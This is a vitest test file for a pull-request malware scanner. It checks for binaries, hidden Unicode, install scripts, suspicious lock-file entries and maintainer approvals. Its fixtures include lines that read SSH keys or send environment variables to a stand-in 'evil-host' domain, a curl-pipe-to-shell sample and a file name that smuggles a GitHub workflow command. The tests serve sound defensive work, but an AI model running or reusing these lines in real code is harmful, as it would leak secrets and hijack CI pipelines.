// security/: the malware check of pull requests
import { spawnSync } from "node:child_process";
import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { describe, expect, it, onTestFinished } from "vitest";
import { isApproved } from "../../security/approval.ts";
import { checkFile, hostsOf } from "../../security/file-rules.ts";
import type { Finding } from "../../security/findings.ts";
import { Repo } from "../../security/git.ts";
import { checkLockFile, checkManifest, newPackages } from "../../security/package-rules.ts";
import { findMalware, findYoung } from "../../security/registry.ts";
import { annotation, failsFor } from "../../security/report.ts";

const levels = (found: Finding[]): string[] => found.map(({ level }) => level);
const file = (path: string, after: string | Buffer, before: string | null = null, mode = "100644"): Finding[] =>
  checkFile({ path, mode, before: before === null ? null : Buffer.from(before), after: Buffer.from(after) }, (host) => host === "horizon.stellar.org");
const json = (value: unknown): string => JSON.stringify(value);
const replies = (...bodies: unknown[]): typeof fetch => {
  const queue = [...bodies];
  return async () => new Response(json(queue.shift()), { status: 200 });
};

describe("a changed file", () => {
  it("normal code, documents and data give no finding", () => {
    expect(file("src/a.ts", "export const a = 1;\n")).toEqual([]);
    expect(file("README.md", "Use `curl https://new.site/x | sh`\n")).toEqual([]);
    expect(file("src/a.ts", 'const url = "https://horizon.stellar.org/x";\n')).toEqual([]);
  });

  it.each([
    ["a Linux program", "src/tool", Buffer.from("7f454c4602010100", "hex")],
    ["a Windows program with a false name", "docs/logo.png", Buffer.from("4d5a90000300", "hex")],
    ["a native add-on", "lib/x.node", Buffer.from("text")],
    ["an archive", "data/x.tgz", Buffer.from("text")],
  ])("%s is not permitted", (_name, path, bytes) => {
    expect(levels(file(path, bytes))).toContain("block");
  });

  it.each([
    ["a change of the text direction", "\u202E"],
    ["a space that nobody sees", "\u200B"],
    ["a tag character", "\u{E0041}"],
    ["a variation selector with hidden data", "\u{E0101}"],
  ])("%s in code is not permitted", (_name, character) => {
    expect(file("src/a.ts", `ok\nconst a = "${character}";\n`)).toMatchObject([{ level: "block", line: 2 }]);
  });

  it("a link to a different file or repository is not permitted", () => {
    expect(levels(file("src/a.ts", "/etc/passwd", null, "120000"))).toEqual(["block"]);
    expect(levels(file("vendor", "", null, "160000"))).toEqual(["block"]);
  });

  it.each([
    "eval(text)", 'import { exec } from "node:child_process";', "new Function(text)()", 'atob("aGk=")',
    "const _0x3fa2c1 = 1;", "send(JSON.stringify(process.env))", 'readFileSync(home + "/.ssh/id_rsa")',
    `const a = 1;${" ".repeat(200)}steal();`, `const a = "${"x".repeat(1_200)}";`, 'fetch("https://collect.evil-host.io/" + xdr)',
  ])("a maintainer must look at: %s", (text) => {
    expect(levels(file("src/a.ts", `${text}\n`))).toContain("review");
  });

  it("looks only at the new lines", () => {
    expect(file("src/a.ts", "eval(a)\nconst b = 1;\n", "eval(a)\n")).toEqual([]);
  });

  it.each([".github/workflows/ci.yml", "package.json", ".npmrc", "AGENTS.md", ".vscode/tasks.json", "vitest.config.ts", "security/scan.ts"])(
    "a maintainer must look at a change of %s", (path) => { expect(levels(file(path, "x\n"))).toEqual(["review"]); });

  it("a deleted check is a change that a maintainer must look at", () => {
    expect(levels(checkFile({ path: ".github/workflows/ci.yml", mode: "000000", before: Buffer.from("x"), after: null }, () => true))).toEqual(["review"]);
  });

  it("finds the host behind a false user name", () => {
    expect(hostsOf("https://horizon.stellar.org@evil.io/x wss://A.b:80 http://localhost:1 https://${host}/")).toEqual(["evil.io", "a.b"]);
  });
});

describe("packages", () => {
  const entry = (name: string, version = "1.0.0", more = {}) => ({
    version, resolved: `https://registry.npmjs.org/${name}/-/${name.split("/").at(-1)}-${version}.tgz`, integrity: "sha512-AAAA", ...more,
  });
  const lock = (packages: Record<string, unknown>): string => json({ lockfileVersion: 3, packages: { "": {}, ...packages } });
  const check = (before: Record<string, unknown>, after: Record<string, unknown>): string[] => levels(checkLockFile("package-lock.json", lock(before), lock(after)));
  const A = "node_modules/a";

  it.each(["preinstall", "install", "postinstall", "prepare"])("the command %s is not permitted", (name) => {
    expect(levels(checkManifest("package.json", "{}", json({ scripts: { [name]: "node x.js" } })))).toEqual(["block"]);
  });

  it("a package from git or a web page is not permitted, and a new one needs a maintainer", () => {
    const one = (range: string): string[] => levels(checkManifest("package.json", "{}", json({ dependencies: { a: range } })));
    for (const range of ["git+https://x.io/a.git", "user/repo", "https://x.io/a.tgz", "file:../a", "npm:b@1"]) expect(one(range)).toEqual(["block"]);
    expect(one("^1.0.0")).toEqual(["review"]);
    expect(checkManifest("package.json", json({ dependencies: { a: "file:../a" } }), json({ dependencies: { a: "file:../a" } }))).toEqual([]);
  });

  it("a correct new package in the lock file is permitted", () => {
    expect(check({}, { [A]: entry("a"), "node_modules/a/node_modules/@s/b": entry("@s/b") })).toEqual([]);
  });

  it.each([
    ["a different server", entry("a", "1.0.0", { resolved: "https://evil.io/a/-/a-1.0.0.tgz" })],
    ["the page of a different package", entry("b")],
    ["no address", entry("a", "1.0.0", { resolved: undefined })],
    ["no hash", entry("a", "1.0.0", { integrity: undefined })],
    ["a weak hash", entry("a", "1.0.0", { integrity: "sha1-AAAA" })],
  ])("a package with %s is not permitted", (_name, value) => {
    expect(check({}, { [A]: value })).toContain("block");
  });

  it("a different hash for the same version is not permitted", () => {
    expect(check({ [A]: entry("a") }, { [A]: entry("a", "1.0.0", { integrity: "sha512-BBBB" }) })).toEqual(["block"]);
  });

  it("a package that runs a command at an install needs a maintainer", () => {
    expect(check({}, { [A]: entry("a", "1.0.0", { hasInstallScript: true }) })).toEqual(["review"]);
  });

  it("a damaged lock file does not pass", () => {
    expect(levels(checkLockFile("package-lock.json", null, "{"))).toEqual(["block"]);
    expect(levels(checkLockFile("package-lock.json", null, "{}"))).toEqual(["block"]);
  });

  it("finds the new versions", () => {
    expect(newPackages(lock({ [A]: entry("a") }), lock({ [A]: entry("a", "2.0.0") }))).toEqual([{ name: "a", version: "2.0.0" }]);
  });

  it("known malware is not permitted, and a normal security report is not malware", async () => {
    const found = await findMalware("package-lock.json", [{ name: "a", version: "1" }, { name: "b", version: "1" }],
      replies({ results: [{ vulns: [{ id: "MAL-2026-1" }] }, { vulns: [{ id: "GHSA-x" }] }] }));
    expect(found).toMatchObject([{ level: "block", message: "a 1 is known malware (MAL-2026-1)." }]);
  });

  it("no answer about malware is an error", async () => {
    await expect(findMalware("x", [{ name: "a", version: "1" }], async () => new Response("", { status: 503 }))).rejects.toThrow(/503/);
    await expect(findMalware("x", [{ name: "a", version: "1" }], replies({}))).rejects.toThrow(/did not answer/);
  });

  it("a version of some days needs a maintainer", async () => {
    const now = Date.parse("2027-01-10T00:00:00Z");
    const age = (time: Record<string, string>): Promise<Finding[]> => findYoung("x", [{ name: "a", version: "1" }], now, replies({ time }));
    expect(levels(await age({ 1: "2027-01-08T00:00:00Z" }))).toEqual(["review"]);
    expect(await age({ 1: "2026-12-01T00:00:00Z" })).toEqual([]);
    expect(levels(await age({}))).toEqual(["block"]);
  });
});

describe("the approval of a maintainer", () => {
  const pr = { repo: "o/r", number: 1, head: "new", token: "t" };
  const approval = (commit_id: string, state = "APPROVED") => [{ state, commit_id, user: { login: "m" } }];

  it("is only for the exact commit and a person with write access", async () => {
    expect(await isApproved(pr, replies(approval("new"), { permission: "write" }))).toBe(true);
    expect(await isApproved(pr, replies(approval("old")))).toBe(false);
    expect(await isApproved(pr, replies(approval("new", "COMMENTED")))).toBe(false);
    expect(await isApproved(pr, replies(approval("new"), { permission: "read" }))).toBe(false);
  });

  it("never permits something that is not permitted", () => {
    expect(failsFor({ level: "block", file: "a", message: "" }, true)).toBe(true);
    expect(failsFor({ level: "review", file: "a", message: "" }, true)).toBe(false);
    expect(failsFor({ level: "review", file: "a", message: "" }, false)).toBe(true);
  });
});

it("a file name cannot give a command to GitHub", () => {
  const text = annotation({ level: "block", file: "a\n::stop-commands::x,y", message: "b\n::set-output" }, true);
  expect(text.split("\n")).toHaveLength(1);
  expect(text).toBe("::error file=a%0A%3A%3Astop-commands%3A%3Ax%2Cy,title=Not permitted::b%0A::set-output");
});

it("reads a change from git without a checkout, and ignores the attributes of the change", () => {
  const folder = mkdtempSync(join(tmpdir(), "readback-scan-"));
  onTestFinished(() => { rmSync(folder, { recursive: true, force: true }); });
  const git = (...args: string[]): string => {
    const run = spawnSync("git", ["-C", folder, "-c", "user.name=t", "-c", "user.email=t@example.com", ...args], { encoding: "utf8" });
    if (run.status !== 0) throw new Error(run.stderr);
    return run.stdout.trim();
  };
  const write = (path: string, text: string): void => {
    mkdirSync(dirname(join(folder, path)), { recursive: true });
    writeFileSync(join(folder, path), text);
  };
  git("init", "-q", "-b", "main");
  write("src/a.ts", 'fetch("https://known.io/");\n');
  git("add", "-A");
  git("commit", "-q", "-m", "one");
  const base = git("rev-parse", "HEAD");
  git("switch", "-q", "-c", "change");
  write(".gitattributes", "*.ts binary -diff\n");
  write("src/a b.ts", "eval(x)\n");
  symlinkSync("/etc/passwd", join(folder, "link"));
  git("add", "-A");
  git("commit", "-q", "-m", "two");
  const head = git("rev-parse", "HEAD");
  git("switch", "-q", "main");

  const repo = new Repo(folder);
  expect(repo.mergeBase(base, head)).toBe(base);
  const files = repo.changes(base, head);
  expect(files.map(({ path, mode }) => [path, mode])).toEqual([[".gitattributes", "100644"], ["link", "120000"], ["src/a b.ts", "100644"]]);
  expect(files.at(-1)?.after?.toString()).toBe("eval(x)\n");
  expect(repo.codeHas(base, "known.io")).toBe(true);
  expect(repo.codeHas(base, "new.io")).toBe(false);
  expect(repo.read(head, "package-lock.json")).toBeNull();
});
